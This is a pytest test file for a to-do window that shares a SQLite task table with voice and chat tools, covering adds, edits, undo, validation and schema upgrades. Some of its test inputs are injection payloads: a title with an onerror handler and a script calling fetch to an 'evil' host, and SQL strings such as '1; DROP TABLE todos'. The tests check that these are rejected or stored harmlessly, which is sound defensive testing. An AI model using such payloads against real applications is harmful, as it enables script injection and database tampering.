"""What the to-do window reads and writes (tasks_ui.py): the same to-dos voice and chat use. No Qt, real SQLite under tmp_path."""
from __future__ import annotations

import sqlite3
import sys
from datetime import datetime
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from test_tools_common import no_real_os, tree  # noqa: E402,F401  (fixtures)

import tasks_ui as ui  # noqa: E402
import tools  # noqa: E402
import tools.notes as notes  # noqa: E402

tools.load_all()


def call(name: str, **kw):
    return tools.get(name).fn(**kw)


def rows():
    with notes._db() as con:
        return [dict(r) for r in con.execute("SELECT * FROM todos ORDER BY id")]


def got():
    r = ui.tasks()
    assert r["ok"], r
    return r["tasks"]


def ms(s: str) -> int:
    return int(datetime.fromisoformat(s).timestamp() * 1000)


# ------------------------------------------------------------------ the same to-dos as voice and chat

def test_a_to_do_added_by_voice_shows_in_the_window_and_one_added_in_the_window_is_listed_by_voice(tree):
    call("add_todo", text="buy milk", list_name="shopping")
    call("add_todo", text="renew insurance")
    t = got()
    assert [(x["t"], x["list"], x["due"], x["pri"], x["done"], x["ord"]) for x in t] == [
        ("buy milk", "shopping", "", 0, False, 0.0), ("renew insurance", "todo", "", 0, False, 0.0)]
    assert ui.add("Call the bank", "2026-11-14", 1)["ok"]
    listed = call("list_todos")
    assert "Call the bank" in listed.local_view and ", due 2026-11-14 *" in listed.local_view
    assert "Call the bank" not in listed.cloud_view                           # private: titles stay local
    assert "buy milk (shopping)" in listed.local_view and "buy milk (shopping), due" not in listed.local_view


def test_a_to_do_finished_by_voice_is_in_the_logbook_with_its_finish_time(tree):
    call("add_todo", text="water the plants")
    call("complete_todo", text="water the plants")
    (x,) = got()
    assert x["done"] is True and x["at"] == ms(rows()[0]["done_at"]) and x["at"] > 0


def test_open_tasks_come_first_and_finished_ones_newest_first(tree):
    for n in ("a", "b", "c"):
        call("add_todo", text=n)
    call("complete_todo", text="a")
    call("complete_todo", text="c")
    with notes._db() as con:
        con.execute("UPDATE todos SET done_at = '2026-01-01T09:00:00' WHERE text = 'a'")
        con.execute("UPDATE todos SET done_at = '2026-02-01T09:00:00' WHERE text = 'c'")
    assert [(x["t"], x["done"]) for x in got()] == [("b", False), ("c", True), ("a", True)]


def test_a_finished_task_without_a_finish_time_falls_back_to_when_it_was_made(tree):
    call("add_todo", text="old one")
    with notes._db() as con:
        con.execute("UPDATE todos SET done = 1, done_at = NULL, created = '2026-03-04T10:00:00'")
    assert got()[0]["at"] == ms("2026-03-04T10:00:00")


def test_the_window_returns_at_most_a_thousand_finished_tasks_newest_first(tree):
    with notes._db() as con:
        con.executemany("INSERT INTO todos (text, done, created, done_at) VALUES (?, 1, '2026-01-01T00:00:00', ?)",
                        [(f"t{i}", f"2026-01-01T00:{i // 60:02d}:{i % 60:02d}") for i in range(1005)])
    r = got()
    assert len(r) == ui.MAX_DONE and r[0]["t"] == "t1004"


# ------------------------------------------------------------------ add

def test_add_stores_a_task_last_in_order_and_writes_the_readable_copy(tree):
    a, b = ui.add("First", "", 0), ui.add("Second", "2026-11-14", 1)
    assert a["ok"] and b["ok"] and b["id"] == a["id"] + 1
    r1, r2 = rows()
    assert (r1["text"], r1["list_name"], r1["due"], r1["pri"], r1["done"]) == ("First", "todo", None, 0, 0)
    assert (r2["due"], r2["pri"]) == ("2026-11-14", 1) and r2["ord"] == r1["ord"] + 1
    md = (tree.notes / "todos.md").read_text(encoding="utf-8")
    assert "- [ ] First" in md and "- [ ] Second" in md


@pytest.mark.parametrize("title,due", [("", ""), ("   ", ""), (None, ""), (5, ""), ("x", "2026-11-31"), ("x", "14/11/2026"), ("x", "tomorrow"),
                                       ("x", 5), ("x", "0001-01-01"), ("x", "9999-12-31"), ("x", "2026-11-14T10:00")])
def test_add_refuses_what_it_cannot_read(tree, title, due):
    r = ui.add(title, due, 0)
    assert r["ok"] is False and r["error"] and rows() == []


def test_titles_lose_control_characters_and_are_cut(tree):
    ui.add("a\x00b\nc\x7f" + "x" * 500, "", "yes")
    r = rows()[0]
    assert r["text"].startswith("a b c ") and len(r["text"]) == ui.MAX_TITLE and "\x00" not in r["text"] and r["pri"] == 0


def test_a_script_in_a_title_is_stored_as_text_only(tree):
    t = '<img src=x onerror="alert(1)"><script>fetch("http://evil")</script>'
    assert ui.add(t, "", 0)["ok"] and got()[0]["t"] == t


# ------------------------------------------------------------------ save (edit, tick, reorder, undo)

def task(**kw):
    base = {"id": "1", "t": "Call the bank", "due": "", "pri": 0, "done": False, "at": 0, "ord": 1, "c": 0, "list": "todo"}
    base.update(kw)
    return base


def test_save_changes_title_date_and_priority(tree):
    ui.add("Call the bank", "", 0)
    r = ui.save(task(t="Call the bank about the loan", due="2026-11-14", pri=1))
    assert r == {"ok": True, "id": 1, "action": "update"}
    x = rows()[0]
    assert (x["text"], x["due"], x["pri"], x["done"], x["done_at"]) == ("Call the bank about the loan", "2026-11-14", 1, 0, None)
    assert ui.save(task(t="Call the bank about the loan", due="", pri=0))["ok"] and rows()[0]["due"] is None


def test_ticking_and_unticking_set_and_clear_the_finish_time(tree):
    ui.add("Call the bank", "", 0)
    when = ms("2026-11-05T10:30:00")
    r = ui.save(task(done=True, at=when))
    assert r["action"] == "complete" and rows()[0]["done"] == 1 and rows()[0]["done_at"] == "2026-11-05T10:30:00"
    assert got()[0]["at"] == when
    r = ui.save(task(done=False, at=0))
    assert r["action"] == "reopen" and rows()[0]["done"] == 0 and rows()[0]["done_at"] is None


def test_editing_a_finished_task_keeps_when_it_was_finished(tree):
    ui.add("Call the bank", "", 0)
    ui.save(task(done=True, at=ms("2026-11-05T10:30:00")))
    ui.save(task(t="Call the bank today", done=True, at=ms("2026-11-05T10:30:00")))
    assert rows()[0]["done_at"] == "2026-11-05T10:30:00" and rows()[0]["text"] == "Call the bank today"
    ui.save(task(t="Call the bank today", done=True, at=0))                           # no time sent: the stored one stays
    assert rows()[0]["done_at"] == "2026-11-05T10:30:00"


def test_reordering_is_labelled_a_reorder_and_changes_only_the_order(tree):
    ui.add("A", "", 0)
    ui.add("B", "", 0)
    r = ui.save(task(id="1", t="A", ord=2.5))
    assert r["action"] == "reorder" and [x["ord"] for x in got()] == [2.5, 2.0]


def test_save_never_changes_the_list_name_or_creation_time_of_an_existing_task(tree):
    call("add_todo", text="buy milk", list_name="shopping")
    before = rows()[0]
    assert ui.save(task(t="buy oat milk", list="work", c=123))["ok"]
    after = rows()[0]
    assert (after["list_name"], after["created"], after["text"]) == (before["list_name"], before["created"], "buy oat milk")


@pytest.mark.parametrize("patch", [{"id": "0"}, {"id": "-3"}, {"id": "abc"}, {"id": None}, {"id": True}, {"id": "1; DROP TABLE todos"},
                                   {"id": 10 ** 13}, {"t": ""}, {"t": "  "}, {"t": None}, {"due": "2026-02-30"}, {"due": "soon"}, {"due": 7},
                                   {"at": "now"}, {"at": float("nan")}, {"at": float("inf")}, {"at": -5}, {"at": True}, {"at": 10 ** 15},
                                   {"ord": "x"}, {"ord": float("nan")}, {"ord": 10 ** 15}, {"ord": True}])
def test_save_refuses_what_it_cannot_use_and_changes_nothing(tree, patch):
    ui.add("Call the bank", "", 0)
    before = rows()
    assert ui.save(task(**patch))["ok"] is False
    assert rows() == before


@pytest.mark.parametrize("bad", [None, "x", [], 5, True])
def test_save_refuses_a_task_that_is_not_an_object(tree, bad):
    assert ui.save(bad)["ok"] is False and rows() == []


def test_the_page_cannot_invent_row_ids(tree):
    ui.add("Real", "", 0)
    r = ui.save(task(id="999", t="Invented"))
    assert r["ok"] is False and len(rows()) == 1
    ui.add("Next", "", 0)
    assert rows()[-1]["id"] == 2                                                      # the next real id is not pushed up


# ------------------------------------------------------------------ delete and undo

def test_remove_then_save_brings_the_task_back_with_the_same_id_list_and_time(tree):
    call("add_todo", text="buy milk", list_name="shopping")
    ui.add("Other", "", 0)
    made = rows()[0]["created"]
    r = ui.remove("1")
    assert r["ok"] and r["task"]["list"] == "shopping" and [x["t"] for x in got()] == ["Other"]
    back = ui.save(r["task"])
    assert back == {"ok": True, "id": 1, "action": "restore"}
    x = [y for y in rows() if y["id"] == 1][0]
    assert (x["text"], x["list_name"], x["created"]) == ("buy milk", "shopping", made)
    ui.add("Third", "", 0)
    assert rows()[-1]["id"] == 3                                                       # ids keep counting up


def test_remove_of_a_task_that_is_gone_or_nonsense_is_an_error(tree):
    assert ui.remove(5)["ok"] is False
    for bad in (None, "x", 0, -1, True, "1 OR 1=1"):
        assert ui.remove(bad)["ok"] is False


def test_a_removed_finished_task_comes_back_finished_at_the_same_time(tree):
    ui.add("Call the bank", "2026-11-14", 1)
    ui.save(task(done=True, at=ms("2026-11-05T10:30:00"), due="2026-11-14", pri=1))
    r = ui.remove(1)
    ui.save(r["task"])
    x = rows()[0]
    assert (x["done"], x["done_at"], x["due"], x["pri"]) == (1, "2026-11-05T10:30:00", "2026-11-14", 1)


def test_clear_done_deletes_only_the_finished_tasks_it_was_given_and_restore_many_undoes_it(tree):
    for n in ("a", "b", "c", "d"):
        ui.add(n, "", 0)
    ui.save(task(id="1", t="a", done=True, at=ms("2026-11-05T09:00:00")))
    ui.save(task(id="2", t="b", done=True, at=ms("2026-11-05T09:30:00")))
    ui.save(task(id="3", t="c", done=True, at=ms("2026-11-05T09:45:00")))
    r = ui.clear_done(["1", "2", "4", "99", None, "x"])                                # 4 is open, 99 does not exist, 3 was not asked for
    assert r["ok"] and r["count"] == 2 and sorted(x["t"] for x in r["removed"]) == ["a", "b"]
    assert sorted(x["t"] for x in got()) == ["c", "d"]
    back = ui.restore_many(r["removed"])
    assert back == {"ok": True, "count": 2} and sorted(x["t"] for x in got()) == ["a", "b", "c", "d"]
    assert ui.restore_many(r["removed"]) == {"ok": True, "count": 0}                   # already there: left alone


@pytest.mark.parametrize("bad", [None, "x", 5, {}, True])
def test_clear_done_and_restore_many_refuse_what_is_not_a_list(tree, bad):
    ui.add("a", "", 0)
    assert ui.clear_done(bad)["ok"] is False and ui.restore_many(bad)["ok"] is False
    assert len(rows()) == 1


def test_restore_many_skips_junk_items(tree):
    ui.add("a", "", 0)
    ui.remove(1)
    assert ui.restore_many([None, 5, "x", {}, {"id": "abc"}, {"id": "1", "t": "a", "ord": 1}]) == {"ok": True, "count": 1}


def test_every_change_rewrites_the_readable_copy(tree):
    ui.add("Call the bank", "", 0)
    md = lambda: (tree.notes / "todos.md").read_text(encoding="utf-8")  # noqa: E731
    assert "- [ ] Call the bank" in md()
    ui.save(task(done=True, at=ms("2026-11-05T10:30:00")))
    assert "- [x] Call the bank" in md()
    ui.remove(1)
    assert "Call the bank" not in md()


# ------------------------------------------------------------------ the new columns

def test_a_database_from_before_the_new_columns_is_upgraded_and_keeps_its_to_dos(tree):
    db = tree.data / "zynx.db"
    con = sqlite3.connect(db)
    con.execute("CREATE TABLE todos (id INTEGER PRIMARY KEY AUTOINCREMENT, text TEXT NOT NULL, list_name TEXT NOT NULL DEFAULT 'todo', "
                "done INTEGER NOT NULL DEFAULT 0, created TEXT NOT NULL, done_at TEXT)")
    con.execute("INSERT INTO todos (text, list_name, created) VALUES ('old item', 'shopping', '2026-10-01T10:00:00')")
    con.commit()
    con.close()
    assert [(x["t"], x["list"], x["due"], x["pri"]) for x in got()] == [("old item", "shopping", "", 0)]
    assert ui.save(task(t="old item", due="2026-11-14", pri=1))["ok"] and got()[0]["due"] == "2026-11-14"
    assert call("complete_todo", text="old item").ok                                   # the tools are unaffected


def test_the_tools_do_not_know_about_dates_or_priority_and_still_work(tree):
    r = call("add_todo", text="plain")
    assert r.ok and rows()[0]["due"] is None and rows()[0]["pri"] == 0
    for name in ("add_todo", "list_todos", "complete_todo"):
        assert not {"due", "pri", "ord"} & set(tools.get(name).schema["function"]["parameters"]["properties"])
